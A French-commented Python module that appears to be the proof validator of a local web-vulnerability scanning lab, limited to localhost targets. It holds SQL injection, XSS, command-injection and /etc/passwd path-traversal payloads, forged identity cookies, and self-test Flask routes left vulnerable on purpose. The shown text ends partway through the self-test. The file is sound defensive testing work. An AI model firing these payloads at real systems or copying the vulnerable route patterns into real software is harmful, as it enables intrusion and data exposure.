"""
CERVEAU C — le validateur de preuve.

Rôle : A (le fuzzer) et B (le raisonneur) ne font que SUSPECTER des failles.
Un soupçon n'est pas une preuve : un code HTTP 500 peut être un bug sans
rapport, un modèle de langage peut halluciner. Le validateur tranche, pour
chaque soupçon, en forgeant lui-même un PAYLOAD DE PREUVE et en l'envoyant à
la cible — sans jamais rien détruire — pour observer un comportement sans
AUCUNE ambiguïté possible.

Méthode, pour chaque type de faille :
  - SQLi  : preuve "booléenne" — un payload dont la condition est TOUJOURS
            VRAIE et un payload dont la condition est TOUJOURS FAUSSE doivent
            produire des réponses nettement différentes. Si c'est le cas,
            l'attaquant contrôle bel et bien la logique de la requête SQL.
            (Cette preuve ne dépend d'aucune connaissance du schéma de la
            base : elle marche à l'aveugle, comme un vrai attaquant.)
  - XSS   : preuve directe — un payload avec un marqueur unique doit
            ressortir TEL QUEL (non échappé) dans le HTML renvoyé. S'il est
            échappé (&lt;script&gt;...), ce n'est pas exploitable : faux positif.
  - Auth cassée : CONTRÔLE SYSTÉMATIQUE, indépendant des soupçons de A et B,
            sur TOUTE route où route_linker a repéré une identité lue
            depuis un cookie/header (quel que soit son nom). Un chercheur
            en sécurité teste toujours les frontières d'authentification,
            même sans alerte préalable. Preuve DIFFÉRENTIELLE, sans rien
            connaître du domaine : une requête SANS identité (référence)
            doit donner la même réponse qu'une requête avec une identité
            forcée, SI l'appli vérifie vraiment cette identité ; sinon,
            elle fait confiance à la valeur brute.

Chaque vérification débouche sur un verdict : FAILLE CONFIRMÉE, FAUX POSITIF,
ou NON TESTABLE (ex: cible injoignable), toujours avec la preuve brute jointe.

Usage :
    python agent/validator.py --url http://127.0.0.1:8000
    python agent/validator.py --self-test     # teste les sondes sans le labo
"""

import argparse
import json
import os
import random
import re
import time
from dataclasses import dataclass, asdict, field

import requests

from route_linker import (
    build_route_index, find_routes_for_finding, candidate_params, identity_routes,
    concrete_path, path_with_param,
)


BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DEFAULT_FUZZER_IN = os.path.join(BASE_DIR, "..", "data", "findings_fuzzer.json")
DEFAULT_REASONER_IN = os.path.join(BASE_DIR, "..", "data", "findings_reasoner.json")
DEFAULT_OUT = os.path.join(BASE_DIR, "..", "data", "findings_validated.json")
DEFAULT_SOURCE = os.path.join(BASE_DIR, "..", "target")


@dataclass
class Verdict:
    target: str             # ex: "GET /search (param=q)"
    vuln_type: str
    verdict: str             # "FAILLE CONFIRMÉE" / "FAUX POSITIF" / "NON TESTABLE"
    suspected_by: list       # ["fuzzer", "reasoner", "validateur (contrôle systématique)"]
    reasoning: str
    proof: dict              # requêtes/réponses brutes qui justifient le verdict
    timestamp: float = field(default_factory=time.time)


# ---------------------------------------------------------------------------
# Étape 1 : rassembler les soupçons de A et B
# ---------------------------------------------------------------------------
def load_suspects(fuzzer_path, reasoner_path, source_dir=DEFAULT_SOURCE):
    """Construit la liste des (méthode, chemin, paramètre, type) à vérifier.

    Deux sources, désormais TOUTES DEUX capables de créer de vraies cibles
    de test (pas seulement de la corroboration) :

      - Le fuzzer (A) donne directement un emplacement RUNTIME (méthode,
        URL, paramètre) : on les prend tels quels.
      - Le raisonneur (B) ne connaît que des numéros de ligne dans le code.
        On les RÉSOUT en route Flask réelle avec route_linker (analyse
        statique par AST : quelle route rend ce template, ou contient
        cette ligne, et quels paramètres HTTP lit-elle ?). Une trouvaille
        de B peut donc désormais produire une cible qu'A n'a jamais
        suspectée — utile si le fuzzer n'a pas exploré cette route, ou pas
        deviné ce nom de paramètre.

    Quand la résolution échoue (route non trouvée, type non testable par
    une sonde), B sert au moins de corroboration textuelle par type, comme
    avant : ça renforce la confiance globale sans créer de cible.
    """
    suspects = {}

    # priorité si une même cible est vue via plusieurs transports : le plus
    # spécifique gagne (un param de chemin N'EST pas un param de corps ; une
    # API REST lit du JSON plutôt que du form).
    _PARAM_IN_RANK = {"query": 0, "form": 1, "json": 2, "path": 3}

    def _add(method, path, param, vtype, who, param_in="query"):
        key = (method, path, param, vtype)
        s = suspects.setdefault(key, {
            "method": method, "path": path, "param": param,
            "type": vtype, "suspected_by": set(), "param_in": param_in,
        })
        s["suspected_by"].add(who)
        if _PARAM_IN_RANK[param_in] > _PARAM_IN_RANK[s["param_in"]]:
            s["param_in"] = param_in

    if os.path.exists(fuzzer_path):
        with open(fuzzer_path, "r", encoding="utf-8") as fh:
            fuzzer_findings = json.load(fh)
        for f in fuzzer_findings:
            for sig in f.get("signals", []):
                vtype = sig["type"]
                if vtype not in PROBES:
                    continue        # pas de sonde pour ce type -> on ignore
                _add(f["method"], f["path"], f["param"], vtype, "fuzzer",
                     "query" if f["method"].upper() == "GET" else "form")

    if os.path.exists(reasoner_path):
        with open(reasoner_path, "r", encoding="utf-8") as fh:
            reasoner_findings = json.load(fh)
        verified = [f for f in reasoner_findings if f.get("verified")]

        routes = build_route_index(source_dir)
        for f in verified:
            vtype = f["type"]
            if vtype not in PROBES:
                continue
            for route in find_routes_for_finding(f["file"], f["line"], routes):
                for method, param, param_in in candidate_params(route):
                    # un param de CHEMIN a besoin du chemin BRUT (avec ':name')
                    # pour y injecter ; les autres, du chemin concret.
                    path = route.path if param_in == "path" else concrete_path(route.path)
                    _add(method, path, param, vtype,
                         f"reasoner (L{f['line']} {f['file']} -> route)", param_in)

        reasoner_types = {f["type"] for f in verified}
        for key, s in suspects.items():
            if s["type"] in reasoner_types:
                s["suspected_by"].add("reasoner (corroboration par type)")

    return suspects


def _origin_label(suspected_by):
    """Étiquette courte, lisible dans un terminal ou une carte du dashboard,
    résumant QUI a produit cette cible de test. Distingue explicitement
    « B a résolu une ligne en route » (la nouveauté) de la simple
    corroboration par type, et du fuzzer."""
    has_route_link = any(s.startswith("reasoner (L") for s in suspected_by)
    labels = []
    if "fuzzer" in suspected_by:
        labels.append("A")
    if has_route_link:
        labels.append("B→route")
    elif "reasoner (corroboration par type)" in suspected_by:
        labels.append("B (corroboration)")
    if not labels:
        labels.append("?")
    return " + ".join(labels)


# ---------------------------------------------------------------------------
# Étape 2 : les sondes de preuve, une par type de faille
# ---------------------------------------------------------------------------
def _send(session, base_url, method, path, param, value, fixed=None, param_in="query"):
    """Envoie une requête en plaçant `value` dans `param`, selon `param_in` :

      - "query" : ?param=value (transporté en querystring, pour GET)
      - "form"  : corps application/x-www-form-urlencoded (Flask request.form)
      - "json"  : corps application/json (API REST Express, req.body)
      - "path"  : value injectée DANS un segment de chemin (ex: '/ftp/:file'
                  -> '/ftp/<value>'), pour une traversée de répertoire. `path`
                  doit alors contenir les ':name' bruts (route.path).

    Choisir le bon transport est indispensable sur une vraie appli : envoyer
    du form à une route qui ne lit que du JSON, ou en query un paramètre qui
    vit dans le chemin, laisserait l'entrée VIDE et la preuve conclurait à
    tort « FAUX POSITIF » (faux négatif de C)."""
    m = (method or "GET").upper()
    sender = {"GET": session.get, "POST": session.post, "PUT": session.put,
              "PATCH": session.patch, "DELETE": session.delete}.get(m, session.get)

    if param_in == "path":
        # `path` est le chemin BRUT (avec ':name') ; value déjà encodée par
        # l'appelant, on ne ré-encode pas le chemin.
        url = base_url.rstrip("/") + path_with_param(path, param, value)
        return sender(url, timeout=10)

    # pour les autres, `path` arrive déjà concret (sans ':name').
    url = base_url.rstrip("/") + path
    data = dict(fixed or {})
    data[param] = value
    if param_in == "query":
        return sender(url, params=data, timeout=10)
    if param_in == "json":
        return sender(url, json=data, timeout=10)
    return sender(url, data=data, timeout=10)   # "form"


def probe_sqli(session, base_url, method, path, param, fixed=None, param_in="query"):
    """Preuve booléenne d'injection SQL — ne suppose RIEN du schéma de la
    base. Un payload toujours-vrai et un payload toujours-faux doivent
    produire des réponses nettement différentes si l'entrée contrôle
    vraiment la requête SQL exécutée.

    Le commentaire SQL final ('-- ') neutralise tout ce que l'application
    aurait pu concaténer APRÈS notre entrée (ex: 'AND password = ...' dans
    un formulaire de connexion à deux champs). Sans lui, la technique
    booléenne peut donner un faux négatif : par exemple sur un champ
    'username' d'un login username+password, 'OR 1=1' sans commentaire
    reste neutralisé par le 'AND password = ...' qui suit, à cause des
    priorités SQL (AND avant OR) — observé en pratique sur ce labo."""
    true_payload = "' OR '1'='1' -- "
    false_payload = "' AND '1'='2' -- "
    try:
        r_true = _send(session, base_url, method, path, param, true_payload, fixed, param_in)
        r_false = _send(session, base_url, method, path, param, false_payload, fixed, param_in)
    except requests.RequestException as e:
        return "NON TESTABLE", f"Erreur réseau pendant la preuve : {e}", {}

    len_true, len_false = len(r_true.text), len(r_false.text)
    both_alive = r_true.status_code < 500 and r_false.status_code < 500
    diff_ratio = abs(len_true - len_false) / max(len_true, len_false, 1)

    proof = {
        "payload_toujours_vrai": true_payload,
        "payload_toujours_faux": false_payload,
        "status_vrai": r_true.status_code, "status_faux": r_false.status_code,
        "taille_vraie": len_true, "taille_fausse": len_false,
    }

    if both_alive and diff_ratio > 0.05 and len_true != len_false:
        return "FAILLE CONFIRMÉE", (
            f"La condition TOUJOURS VRAIE ({true_payload!r}) renvoie "
            f"{len_true} octets, la condition TOUJOURS FAUSSE "
            f"({false_payload!r}) en renvoie {len_false} : l'application "
            f"exécute une logique SQL différente selon l'entrée -> "
            f"l'attaquant contrôle la requête."
        ), proof

    return "FAUX POSITIF", (
        "Les réponses aux payloads vrai/faux sont quasi identiques : aucune "
        "preuve que l'entrée influence la logique SQL exécutée."
    ), proof


def probe_xss(session, base_url, method, path, param, fixed=None, param_in="query"):
    """Preuve directe de XSS réfléchi ou stocké : le payload (avec un
    marqueur unique, pour éviter tout faux positif par coïncidence) doit
    ressortir TEL QUEL, non échappé, dans le HTML renvoyé."""
    marker = f"zdlab{int(time.time() * 1000) % 100000}"
    payload = f"<script>/*{marker}*/alert(1)</script>"

    try:
        r = _send(session, base_url, method, path, param, payload, fixed, param_in)
        # Pour un formulaire POST (ex: livre d'or), le payload est stocké :
        # il faut recharger la page en GET pour voir s'il ressort.
        page = session.get(base_url.rstrip("/") + concrete_path(path), timeout=10) if method == "POST" else r
    except requests.RequestException as e:
        return "NON TESTABLE", f"Erreur réseau pendant la preuve : {e}", {}

    body = page.text
    proof = {"payload": payload, "status": page.status_code}

    if payload in body:
        idx = body.find(payload)
        proof["extrait"] = body[max(0, idx - 40): idx + len(payload) + 40]
        return "FAILLE CONFIRMÉE", (
            f"Le payload {payload!r} apparaît TEL QUEL (non échappé) dans la "
            f"réponse HTML : un navigateur l'exécuterait réellement."
        ), proof

    escaped = payload.replace("<", "&lt;").replace(">", "&gt;")
    if escaped in body:
        return "FAUX POSITIF", (
            "Le payload est présent mais HTML-échappé par l'application "
            "(converti en &lt;script&gt;...) : un navigateur ne "
            "l'exécuterait pas."
        ), proof

    return "NON TESTABLE", (
        "Le payload n'apparaît pas du tout dans la réponse relue."
    ), proof


def probe_command_injection(session, base_url, method, path, param, fixed=None, param_in="query"):
    """Preuve SÛRE et NON DESTRUCTIVE d'injection de commande système.

    On n'exécute RIEN de dangereux : pas de lecture de fichier, pas de
    suppression, pas d'accès réseau. On s'appuie sur une arithmétique de
    shell avec deux nombres aléatoires — `$((a*b))`. Si la réponse contient
    le RÉSULTAT CALCULÉ (ex: 697) alors que la requête, elle, ne contenait
    que l'expression `$((17*41))`, c'est que le shell a bel et bien évalué
    notre injection : seule une vraie exécution shell peut produire ce
    nombre. Les deux nombres aléatoires écartent toute coïncidence ou cache.

    Si seul le texte brut du payload ressort (sans le résultat calculé),
    c'est au pire de la réflexion type XSS, pas une exécution -> FAUX
    POSITIF. C'est la même philosophie différentielle que les autres sondes :
    une preuve que seul le bug peut produire."""
    a = random.randint(100, 999)
    b = random.randint(100, 999)
    expected = f"zd{a * b}"                       # le marqueur = le RÉSULTAT
    expr = f"$(({a}*{b}))"                         # ce que le shell doit calculer
    # Plusieurs ruptures de contexte shell courantes : séparateur de commande,
    # ET logique, pipe, et substitution en backticks. Une seule qui marche
    # suffit à prouver l'exécution. Le ` #` final est un COMMENTAIRE shell qui
    # neutralise tout ce que l'appli aurait concaténé APRÈS notre entrée (ex:
    # « | wc -w ») — sinon ce suffixe peut consommer notre marqueur (vu en
    # pratique). Même principe que le `-- ` de la sonde SQLi.
    payloads = [
        f"; echo zd{expr} #",
        f"&& echo zd{expr} #",
        f"| echo zd{expr} #",
        f"`echo zd{expr}` #",
        f"$(echo zd{expr}) #",
    ]
    tried = []
    for payload in payloads:
        try:
            r = _send(session, base_url, method, path, param, payload, fixed, param_in)
        except requests.RequestException:
            continue
        page_txt = r.text if method == "GET" else (
            session.get(base_url.rstrip("/") + concrete_path(path), timeout=10).text)
        tried.append(payload)
        if expected in page_txt:
            idx = page_txt.find(expected)
            return "FAILLE CONFIRMÉE", (
                f"L'injection {payload!r} fait apparaître {expected!r} dans la "
                f"réponse : le shell a CALCULÉ {a}*{b}={a * b}, ce que seule une "
                f"vraie exécution de commande système peut produire (le payload "
                f"envoyé ne contenait que l'expression, pas le résultat)."
            ), {"payload": payload, "resultat_calcule": expected,
                 "extrait": page_txt[max(0, idx - 30): idx + len(expected) + 30]}

    return "FAUX POSITIF", (
        "Aucun des payloads d'injection ne fait apparaître le résultat calculé "
        "par le shell : l'entrée ne semble pas exécutée comme une commande."
    ), {"payloads_essayes": tried}


IDENTITY_CANDIDATES = ("1", "2", "3", "admin", "administrator")


def probe_broken_auth_route(base_url, route):
    """Contrôle SYSTÉMATIQUE des frontières d'authentification, indépendant
    des soupçons de A et B : un chercheur teste toujours ce point, même sans
    alerte préalable, car c'est une classe de faille à fort impact et peu
    coûteuse à vérifier.

    Généralisée (ne connaît RIEN du domaine, contrairement à une version qui
    chercherait un mot précis comme "Administrateur" dans la réponse) :
    route_linker a repéré statiquement que cette route lit une identité
    depuis un cookie ou un header NON vérifié. La preuve est différentielle,
    comme pour le SQLi booléen : une requête SANS AUCUNE identité (baseline)
    doit donner la MÊME réponse qu'une requête avec une identité forcée, SI
    l'application vérifie vraiment cette identité. Si forcer une valeur
    (sans jamais s'être connecté) change la réponse, l'appli fait confiance
    à cette valeur brute -> usurpation d'identité triviale.

    Utilise une session HTTP ISOLÉE (jamais celle des autres sondes) : une
    preuve SQLi réussie sur /login est une VRAIE connexion qui pose un
    cookie de session légitime — le réutiliser ici fausserait la "référence
    sans identité" (observé en pratique : ça masquait complètement la
    faille)."""
    session = requests.Session()
    url = base_url.rstrip("/") + concrete_path(route.path)
    # allow_redirects=False : on veut la réaction DIRECTE de CETTE route (un
    # 302 vers /login est très différent d'un 200 avec la page de compte),
    # pas la page où une redirection mène, qui peut avoir une taille proche
    # par coïncidence et noyer le signal dans la comparaison d'octets.
    try:
        baseline = session.get(url, timeout=10, allow_redirects=False)
    except requests.RequestException as e:
        return "NON TESTABLE", f"Erreur réseau (référence) : {e}", {}

    kind_label = {"cookies": "cookie", "headers": "header"}
    for kind, name in sorted(route.identity_sources):
        for value in IDENTITY_CANDIDATES:
            kwargs = {"cookies": {name: value}} if kind == "cookies" else {"headers": {name: value}}
            try:
                r = session.get(url, timeout=10, allow_redirects=False, **kwargs)
            except requests.RequestException:
                continue
            if r.status_code >= 400:
                continue
            if r.status_code == baseline.status_code and r.text == baseline.text:
                continue   # réponse rigoureusement identique : aucune preuve, pas de signal
            # Au-delà de ce point, le code HTTP OU le corps diffère VRAIMENT de la
            # référence sans identité — déjà une preuve, sans seuil de magnitude :
            # contrairement au SQLi booléen (où une différence de taille massive
            # distingue le signal du bruit), ici le signal utile peut être minime
            # (ex: un nom propre en plus dans la page) — un seuil aurait caché une
            # vraie faille trouvée en pratique sur target2/.
            proof = {
                "identite_forcee": f"{kind}:{name}={value}",
                "status_reference": baseline.status_code, "status_force": r.status_code,
                "taille_reference": len(baseline.text), "taille_forcee": len(r.text),
            }
            return "FAILLE CONFIRMÉE", (
                f"Forcer le {kind_label[kind]} '{name}={value}' SANS AUCUNE connexion "
                f"préalable change la réponse de {route.path} (HTTP {baseline.status_code} -> "
                f"{r.status_code}, {len(baseline.text)} -> {len(r.text)} octets) par rapport "
                f"à une requête sans aucune identité : l'application fait confiance à cette "
                f"valeur brute."
            ), proof

    return "FAUX POSITIF", (
        f"Forcer des identités candidates sur {route.path} ne change pas la réponse "
        f"par rapport à une requête sans aucune identité : pas de preuve d'usurpation."
    ), {}


# Signature STRUCTURELLE de /etc/passwd (root, uid 0, gid 0) : quasi aucun
# faux positif, et ne révèle rien de sensible (pas de mot de passe — ceux-ci
# sont dans /etc/shadow, que cette sonde ne touche JAMAIS).
_PASSWD_SIG = re.compile(r"root:[^:\n]*:0:0:")


def probe_path_traversal(session, base_url, method, path, param, fixed=None, param_in="query"):
    """Preuve SÛRE et NON DESTRUCTIVE de traversée de répertoire / lecture de
    fichier arbitraire.

    SÉCURITÉ (règle d'or) : ne lit QUE /etc/passwd — fichier world-readable,
    présent sur tout Unix, qui ne contient AUCUN mot de passe (ceux-ci vivent
    dans /etc/shadow, jamais touché). N'écrit rien, ne supprime rien,
    n'exfiltre rien ; l'extrait renvoyé se limite à la LIGNE signature.

    Différentielle comme les autres sondes : une valeur bénigne (référence)
    NE doit PAS contenir la signature de /etc/passwd ; si une séquence de
    traversée la fait apparaître, c'est que l'entrée contrôle réellement le
    chemin lu côté serveur -> lecture de fichier hors périmètre prouvée.

    Deux encodages selon le transport : en querystring/corps, requests encode
    la valeur (on envoie des '../' bruts) ; dans un SEGMENT DE CHEMIN, les '/'
    littéraux seraient normalisés par le client/serveur AVANT le routage (->
    404), donc on encode les slashs ('..%2f') pour viser les file servers du
    type '/ftp/:file' qui décodent côté handler."""
    if param_in == "path":
        seqs = ["..%2f" * d + "etc%2fpasswd" for d in range(1, 9)]
        seqs += ["%2e%2e%2f" * d + "etc%2fpasswd" for d in range(1, 9)]
    else:
        seqs = ["../" * d + "etc/passwd" for d in range(1, 9)]
        seqs += ["....//" * d + "etc/passwd" for d in range(1, 9)]  # filtre qui retire '../' une fois
        seqs += ["/etc/passwd"]                                      # chemin absolu

    # référence : une valeur bénigne ne doit PAS déjà contenir la signature
    try:
        base = _send(session, base_url, method, path, param, "zdbaseline.txt", fixed, param_in)
    except requests.RequestException as e:
        return "NON TESTABLE", f"Erreur réseau (référence) : {e}", {}
    if _PASSWD_SIG.search(base.text):
        return "NON TESTABLE", (
            "La réponse de référence contient déjà la signature de /etc/passwd : "
            "impossible de distinguer une vraie traversée (pas de preuve fiable)."
        ), {}

    tried = []
    for seq in seqs:
        try:
            r = _send(session, base_url, method, path, param, seq, fixed, param_in)
        except requests.RequestException:
            continue
        tried.append(seq)
        m = _PASSWD_SIG.search(r.text)
        if m and r.status_code < 500:
            line = r.text[m.start():r.text.find("\n", m.start()) if "\n" in r.text[m.start():] else m.end()]
            return "FAILLE CONFIRMÉE", (
                f"La séquence de traversée {seq!r} fait renvoyer le contenu de "
                f"/etc/passwd (ligne racine '{line[:60]}…'), absente de la réponse "
                f"de référence : l'entrée contrôle le chemin lu -> lecture de "
                f"fichier arbitraire hors du périmètre prévu."
            ), {"payload": seq, "status": r.status_code, "extrait_ligne": line[:120]}

    return "FAUX POSITIF", (
        "Aucune séquence de traversée ne fait apparaître /etc/passwd : le chemin "
        "semble correctement contraint (pas de lecture hors périmètre prouvée)."
    ), {"sequences_essayees": len(tried)}


# Types de faille pour lesquels on sait forger une preuve runtime.
PROBES = {
    "sqli": probe_sqli,
    "xss": probe_xss,
    "command-injection": probe_command_injection,
    "path-traversal": probe_path_traversal,
}


# ---------------------------------------------------------------------------
# Le validateur
# ---------------------------------------------------------------------------
class Validator:
    def __init__(self, base_url, verbose=True):
        self.base_url = base_url
        self.session = requests.Session()
        self.verbose = verbose
        self.verdicts = []

    def run(self, fuzzer_path=DEFAULT_FUZZER_IN, reasoner_path=DEFAULT_REASONER_IN,
            source_dir=DEFAULT_SOURCE):
        if not any(h in self.base_url for h in ("127.0.0.1", "localhost", "0.0.0.0")):
            raise SystemExit(
                "Refus : le validateur est réservé à une cible LOCALE "
                "(127.0.0.1 / localhost). C'est volontaire."
            )

        suspects = load_suspects(fuzzer_path, reasoner_path, source_dir)
        self._log(f"[validator] {len(suspects)} soupçon(s) de A/B à valider "
                  f"(types testables : {', '.join(PROBES)})")

        for (method, path, param, vtype), s in suspects.items():
            probe = PROBES[vtype]
            origin = _origin_label(s["suspected_by"])
            self._log(f"\n=== Validation : {method} {path} :: {param} ({vtype}) [origine: {origin}] ===")
            verdict, reasoning, proof = probe(self.session, self.base_url, method, path, param,
                                              None, s.get("param_in", "query"))
            self._record(f"{method} {path} (param={param})", vtype,
                        s["suspected_by"], verdict, reasoning, proof)

        # Contrôle systématique, qu'A ou B l'aient suspecté ou non : TOUTE
        # route qui lit une identité depuis un cookie/header (repérée
        # statiquement par route_linker), quel que soit le nom de la route
        # ou de l'identifiant — plus besoin de connaître "/account" ou "uid"
        # à l'avance, ça marche sur n'importe quelle cible Flask.
        id_routes = identity_routes(build_route_index(source_dir))
        if not id_routes:
            self._log("\n=== Contrôle systématique : aucune route ne lit d'identité "
                      "via cookie/header détectée ===")
        for route in id_routes:
            idents = ", ".join(f"{k}:{n}" for k, n in sorted(route.identity_sources))
            self._log(f"\n=== Contrôle systématique : authentification sur {route.path} "
                      f"({idents}) [origine: C (contrôle systématique)] ===")
            verdict, reasoning, proof = probe_broken_auth_route(self.base_url, route)
            self._record(f"GET {route.path} (identité: {idents})", "broken-auth",
                        {"validateur (contrôle systématique)"}, verdict, reasoning, proof)

        n_confirmed = sum(1 for v in self.verdicts if v.verdict == "FAILLE CONFIRMÉE")
        self._log(f"\n[validator] terminé : {len(self.verdicts)} vérification(s), "
                  f"{n_confirmed} faille(s) CONFIRMÉE(S)")
        return self.verdicts

    def _record(self, target, vtype, suspected_by, verdict, reasoning, proof):
        v = Verdict(target=target, vuln_type=vtype, verdict=verdict,
                    suspected_by=sorted(suspected_by), reasoning=reasoning, proof=proof)
        self.verdicts.append(v)
        icon = {"FAILLE CONFIRMÉE": "🔴", "FAUX POSITIF": "⚪", "NON TESTABLE": "❓"}.get(verdict, "?")
        self._log(f"  {icon} {verdict} : {reasoning[:160]}")

    def save(self, path):
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as fh:
            json.dump([asdict(v) for v in self.verdicts], fh, ensure_ascii=False, indent=2)
        self._log(f"[validator] résultats écrits dans {path}")

    def _log(self, msg):
        if self.verbose:
            print(msg)


# ---------------------------------------------------------------------------
# Auto-test SANS le vrai labo : on monte une mini-cible jetable en mémoire
# (une vulnérable, une saine) pour prouver que les sondes jugent bien.
# ---------------------------------------------------------------------------
def self_test():
    import sqlite3
    import threading
    from flask import Flask, request

    print("[self-test] démarrage d'une mini-cible jetable (vulnérable + saine)\n")

    import tempfile
    app = Flask(__name__)
    conn = sqlite3.connect(":memory:", check_same_thread=False)
    conn.execute("CREATE TABLE t (name TEXT)")
    conn.execute("INSERT INTO t VALUES ('alice'), ('bob')")

    # dossier « servi » pour les sondes de traversée : un fichier anodin dedans,
    # /etc/passwd au-dehors (ce que la traversée doit atteindre).
    dl_dir = tempfile.mkdtemp(prefix="zd-dl-")
    with open(os.path.join(dl_dir, "ok.txt"), "w") as fh:
        fh.write("contenu anodin")

    @app.route("/download")
    def download():                                       # volontairement troué
        name = request.args.get("file", "")
        try:
            with open(os.path.join(dl_dir, name), "r", errors="replace") as fh:
                return fh.read()
        except Exception as e:
            return str(e), 500

    @app.route("/download_safe")
    def download_safe():
        name = os.path.basename(request.args.get("file", ""))   # neutralise '../'
        try:
            with open(os.path.join(dl_dir, name), "r", errors="replace") as fh:
                return fh.read()
        except Exception as e:
            return str(e), 404

    @app.route("/echo/<name>")
    def echo(name):                      # sert à prouver l'injection en CHEMIN
        return f"segment={name}"

    @app.route("/vuln")
    def vuln():
        q = request.args.get("q", "")
        sql = "SELECT name FROM t WHERE name = '" + q + "'"   # volontairement troué
        try:
            rows = conn.execute(sql).fetchall()
        except Exception as e:
            return str(e), 500
        return repr(rows)

    @app.route("/safe")
    def safe():
        q = request.args.get("q", "")
        rows = conn.execute("SELECT name FROM t WHERE name = ?", (q,)).fetchall()
        return repr(rows)

    @app.route("/xss_vuln")
    def xss_vuln():
        q = request.args.get("q", "")
        return f"<p>{q}</p>"                                   # volontairement troué

    @app.route("/xss_safe")
    def xss_safe():
        from markupsafe import escape
        q = request.args.get("q", "")
        return f"<p>{escape(q)}</p>"

    @app.route("/whoami_vuln")
    def whoami_vuln():
        role = request.cookies.get("role", "guest")   # volontairement troué
        secret = "TOP-SECRET" if role == "admin" else "n/a"
        return f"role={role} secret={secret}"

    @app.route("/whoami_safe")
    def whoami_safe():
        _ = request.cookies.get("role", "guest")       # lu, mais jamais utilisé
        return "role=guest secret=n/a"

    @app.route("/cmd_vuln")
    def cmd_vuln():
        import subprocess
        text = request.args.get("text", "")
        # volontairement troué : entrée concaténée dans une commande shell
        out = subprocess.run("echo " + text, shell=True,
                             capture_output=True, text=True).stdout
        return f"<pre>{out}</pre>"

    @app.route("/cmd_safe")
    def cmd_safe():
        text = request.args.get("text", "")            # réfléchi, jamais exécuté
        return f"<pre>{text}</pre>"

    @app.route("/login_json", methods=["POST"])
    def login_json():
        # Lit UNIQUEMENT le corps JSON (comme une API REST type Juice Shop) :
        # un envoi form-encodé laisserait email vide. Troué : email concaténé.
        body = request.get_json(silent=True) or {}
        email = body.get("email", "")
        sql = "SELECT name FROM t WHERE name = '" + email + "'"   # volontairement troué
        try:
            rows = conn.execute(sql).fetchall()
        except Exception as e:
            return str(e), 500
        return repr(rows)

    port = 58391
    server = threading.Thread(
        target=lambda: app.run(host="127.0.0.1", port=port, debug=False, use_reloader=False),
        daemon=True,
    )
    server.start()
    time.sleep(1.0)   # laisser Flask démarrer

    base_url = f"http://127.0.0.1:{port}"
    session = requests.Session()

    print("--- sonde SQLi sur /vuln (doit être CONFIRMÉE) ---")
    verdict, reasoning, _ = probe_sqli(session, base_url, "GET", "/vuln", "q")
    print(f"  -> {verdict} : {reasoning[:100]}")
    assert verdict == "FAILLE CONFIRMÉE"

    print("--- sonde SQLi sur /safe (doit être FAUX POSITIF) ---")
    verdict, reasoning, _ = probe_sqli(session, base_url, "GET", "/safe", "q")
    print(f"  -> {verdict} : {reasoning[:100]}")
    assert verdict == "FAUX POSITIF"

    print("--- sonde XSS sur /xss_vuln (doit être CONFIRMÉE) ---")
    verdict, reasoning, _ = probe_xss(session, base_url, "GET", "/xss_vuln", "q")
    print(f"  -> {verdict} : {reasoning[:100]}")
    assert verdict == "FAILLE CONFIRMÉE"

    print("--- sonde XSS sur /xss_safe (doit être FAUX POSITIF) ---")
    verdict, reasoning, _ = probe_xss(session, base_url, "GET", "/xss_safe", "q")
    print(f"  -> {verdict} : {reasoning[:100]}")
    assert verdict == "FAUX POSITIF"

    print("--- sonde command-injection sur /cmd_vuln (doit être CONFIRMÉE) ---")
    verdict, reasoning, _ = probe_command_injection(session, base_url, "GET", "/cmd_vuln", "text")
    print(f"  -> {verdict} : {reasoning[:100]}")
    assert verdict == "FAILLE CONFIRMÉE"

    print("--- sonde command-injection sur /cmd_safe (doit être FAUX POSITIF) ---")
    verdict, reasoning, _ = probe_command_injection(session, base_url, "GET", "/cmd_safe", "text")
    print(f"  -> {verdict} : {reasoning[:100]}")
    assert verdict == "FAUX POSITIF"

    print("--- sonde SQLi sur /login_json en corps JSON (doit être CONFIRMÉE) ---")
    verdict, reasoning, _ = probe_sqli(session, base_url, "POST", "/login_json", "email",
                                       param_in="json")
    print(f"  -> {verdict} : {reasoning[:100]}")
    assert verdict == "FAILLE CONFIRMÉE", "une route REST JSON doit être prouvée en JSON"

    print("--- même route en FORM (doit ÉCHOUER : prouve que l'encodage compte) ---")
    verdict, _, _ = probe_sqli(session, base_url, "POST", "/login_json", "email",
                               param_in="form")
    print(f"  -> {verdict} (form n'atteint pas req.get_json)")
    assert verdict != "FAILLE CONFIRMÉE", (
        "en form-encodé, le corps JSON reste vide : la preuve ne doit PAS passer, "
        "ce qui justifie le choix d'encodage selon le framework")

    print("--- sonde path-traversal sur /download (doit être CONFIRMÉE) ---")
    verdict, reasoning, _ = probe_path_traversal(session, base_url, "GET", "/download", "file")
    print(f"  -> {verdict} : {reasoning[:100]}")
    assert verdict == "FAILLE CONFIRMÉE", "la traversée ../../etc/passwd doit être prouvée"

    print("--- sonde path-traversal sur /download_safe (doit être FAUX POSITIF) ---")
    verdict, reasoning, _ = probe_path_traversal(session, base_url, "GET", "/download_safe", "file")
    print(f"  -> {verdict} : {reasoning[:100]}")
    assert verdict == "FAUX POSITIF", "basename() contraint le chemin : pas de traversée"

    print("--- plomberie param de CHEMIN : _send(param_in='path') injecte dans le segment ---")
    r = _send(session, base_url, "GET", "/echo/<name>", "name", "ZDMARKER", param_in="path")
    print(f"  -> réponse : {r.text[:40]!r}")
    assert "ZDMARKER" in r.text, "la valeur doit atterrir DANS le segment de chemin"

    # route_linker a besoin d'un VRAI fichier source à lire (il ne lit jamais
    # la mémoire du processus) : on écrit sur disque le même code que les
    # routes whoami_* ci-dessus, juste pour que l'AST les repère.
    import tempfile
    with tempfile.TemporaryDirectory() as tmp:
        src_dir = os.path.join(tmp, "target")
        os.makedirs(src_dir)
        with open(os.path.join(src_dir, "app.py"), "w", encoding="utf-8") as fh:
            fh.write(
                '@app.route("/whoami_vuln")\n'
                'def whoami_vuln():\n'
                '    role = request.cookies.get("role", "guest")\n'
                '    return f"role={role}"\n'
                '\n'
                '@app.route("/whoami_safe")\n'
                'def whoami_safe():\n'
                '    _ = request.cookies.get("role", "guest")\n'
                '    return "role=guest"\n'
            )
        routes = build_route_index(src_dir)
        vuln_route = next(r for r in routes if r.path == "/whoami_vuln")
        safe_route = next(r for r in routes if r.path == "/whoami_safe")

